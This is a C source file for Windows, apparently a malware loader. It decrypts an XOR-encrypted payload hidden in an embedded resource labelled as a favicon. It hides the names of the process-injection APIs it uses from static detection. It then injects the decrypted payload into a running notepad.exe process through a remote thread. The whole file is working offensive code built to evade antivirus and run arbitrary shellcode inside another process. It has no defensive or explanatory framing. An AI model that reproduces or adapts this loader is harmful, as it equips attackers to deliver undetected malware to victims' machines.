#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <tlhelp32.h>
#include "resources.h"

unsigned char key[] = "mihir"; 

LPVOID (WINAPI *pVirtualAllocEx)(
    HANDLE hProcess,
    LPVOID lpAddress,
    SIZE_T dwSize,
    DWORD  flAllocationType,
    DWORD  flProtect
);

BOOL (WINAPI *pWriteProcessMemory)(
    HANDLE  hProcess,
    LPVOID  lpBaseAddress,
    LPCVOID lpBuffer,
    SIZE_T  nSize,
    SIZE_T  *lpNumberOfBytesWritten
);

HANDLE (WINAPI *pCreateRemoteThread)(
    HANDLE                 hProcess,
    LPSECURITY_ATTRIBUTES  lpThreadAttributes,
    SIZE_T                 dwStackSize,
    LPTHREAD_START_ROUTINE lpStartAddress,
    LPVOID                 lpParameter,
    DWORD                  dwCreationFlags,
    LPDWORD                lpThreadId
);

void XOR(unsigned char *data, size_t data_len, unsigned char *key, size_t key_len)
{
    if (key_len == 0 || data == NULL || key == NULL)
        return;

    size_t j = 0;
    for (size_t i = 0; i < data_len; i++)
    {
        data[i] = data[i] ^ key[j];
        j = (j + 1) % key_len;
    }
}

int FindTarget(const char *procname) {

    HANDLE hProcSnap;
    PROCESSENTRY32 pe32;
    int pid = 0;

    hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (!Process32First(hProcSnap, &pe32)) {
        CloseHandle(hProcSnap);
        return 0;
    }

    while (Process32Next(hProcSnap, &pe32)) {
        if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
            pid = pe32.th32ProcessID;
            break;
        }
    }

    CloseHandle(hProcSnap);

    return pid;
}

int Inject(HANDLE hProc, unsigned char * payload, unsigned int payload_len){

    LPVOID pRemoteCode = NULL;
    HANDLE hThread = NULL;

    unsigned char sVirtualAllocEx[] = {"\x3b\x00\x1a\x1d\x07\x0c\x05\x29\x05\x1e\x02\x0a\x2d\x11\x72"};
    unsigned char sWriteProcessMemory[] = {"\x3a\x1b\x01\x1d\x17\x3d\x1b\x07\x0a\x17\x1e\x1a\x25\x0c\x1f\x02\x1b\x11\x69"};
    unsigned char sCreateRemoteThread[] = {"\x2e\x1b\x0d\x08\x06\x08\x3b\x0d\x04\x1d\x19\x0c\x3c\x01\x00\x08\x08\x0c\x69"};

    XOR((char *) sVirtualAllocEx, sizeof(sVirtualAllocEx), key, sizeof(key) - 1);
    XOR((char *) sWriteProcessMemory, sizeof(sWriteProcessMemory), key, sizeof(key) - 1);
    XOR((char *) sCreateRemoteThread, sizeof(sCreateRemoteThread), key, sizeof(key) - 1);

    pVirtualAllocEx = GetProcAddress(GetModuleHandle("kernel32.dll"), sVirtualAllocEx);
    pWriteProcessMemory = GetProcAddress(GetModuleHandle("kernel32.dll"), sWriteProcessMemory);
    pCreateRemoteThread = GetProcAddress(GetModuleHandle("kernel32.dll"), sCreateRemoteThread);

    pRemoteCode = pVirtualAllocEx(hProc, NULL, payload_len, MEM_COMMIT, PAGE_EXECUTE_READ);
    pWriteProcessMemory(hProc, pRemoteCode, (PVOID)payload, (SIZE_T)payload_len, (SIZE_T *)NULL);

    hThread = pCreateRemoteThread(hProc, NULL, 0, pRemoteCode, NULL, 0, NULL);
    if (hThread != NULL) {
        WaitForSingleObject(hThread, 500);
        CloseHandle(hThread);
    }
    return -1;
}

int main(void){

    void * exec_mem;
    BOOL rv;
    HANDLE th;
    DWORD oldprotect = 0;
    HGLOBAL resHandle = NULL;
    HRSRC res;

    int pid = 0;
    HANDLE hProc = NULL;

    unsigned char *payload;
    unsigned int payload_len;

    res = FindResource(NULL, MAKEINTRESOURCE(FAVICON_ICO), RT_RCDATA);
    resHandle = LoadResource(NULL, res);
    payload = (char *) LockResource(resHandle);
    payload_len = SizeofResource(NULL, res);

    exec_mem = VirtualAlloc(0, payload_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    printf("%-20s : 0x%-016p\n", "payload addr", (void *)payload);
    printf("%-20s : 0x%-016p\n", "exec_mem addr", (void *)exec_mem);

    RtlMoveMemory(exec_mem, payload, payload_len);

    printf("\nHit me!\n");
    getchar();

    XOR(exec_mem, payload_len, key, sizeof(key)-1);

    pid = FindTarget("notepad.exe");

    if (pid) {
        printf("Notepad.exe PID = %d\n", pid);

        hProc = OpenProcess( PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_VM_WRITE, FALSE, (DWORD)pid);

        if (hProc != NULL) {
            Inject(hProc, exec_mem, payload_len);
            CloseHandle(hProc);
        }
    }

    return 0;

}




